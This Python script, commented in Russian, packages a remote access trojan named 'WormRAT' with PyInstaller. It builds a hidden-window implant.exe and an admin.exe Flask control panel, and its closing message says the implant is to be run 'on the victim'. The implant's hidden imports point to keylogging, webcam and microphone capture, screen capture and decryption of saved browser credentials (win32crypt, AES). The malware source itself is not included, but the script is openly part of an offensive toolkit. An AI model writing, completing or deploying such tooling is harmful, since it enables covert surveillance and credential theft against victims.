#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Сборка двух exe: implant.exe и admin.exe

import os
import sys
import subprocess


def собрать_имплант():
    аргументы = [
        sys.executable, "-m", "PyInstaller",
        "--onefile",
        "--noconsole",
        "--name", "implant",
        "--distpath", "dist",
        "--workpath", "build_implant",
        "--specpath", "build_implant",
        "--hidden-import", "pynput.keyboard._win32",
        "--hidden-import", "pynput.mouse._win32",
        "--collect-all", "sounddevice",
        "--collect-all", "cv2",
        "--collect-all", "comtypes",
        "--hidden-import", "pygame",
        "--hidden-import", "screen_brightness_control",
        "--hidden-import", "pycaw",
        "--hidden-import", "win32crypt",
        "--hidden-import", "Crypto.Cipher.AES",
        "--hidden-import", "numpy",
        "--hidden-import", "PIL",
        "--hidden-import", "psutil",
        "--hidden-import", "keyboard",
        "implant.py",
    ]
    print("[*] Сборка implant.py")
    subprocess.run(аргументы, check=True)


def собрать_админку():
    аргументы = [
        sys.executable, "-m", "PyInstaller",
        "--onefile",
        "--noconsole",
        "--name", "admin",
        "--distpath", "dist",
        "--workpath", "build_admin",
        "--specpath", "build_admin",
        "--collect-all", "flask",
        "--collect-all", "jinja2",
        "--collect-all", "werkzeug",
        "server.py",
    ]
    print("[*] Сборка server.py")
    subprocess.run(аргументы, check=True)


def main():
    os.makedirs("dist", exist_ok=True)
    os.makedirs("build_implant", exist_ok=True)
    os.makedirs("build_admin", exist_ok=True)
    print("=" * 50)
    print("Сборка WormRAT — implant.exe + admin.exe")
    print("=" * 50)
    собрать_имплант()
    собрать_админку()
    print()
    print("✅ Готово:")
    print("  dist/implant.exe — запускать на жертве")
    print("  dist/admin.exe   — запускать у себя, откроет браузер с панелью")


if __name__ == "__main__":
    main()
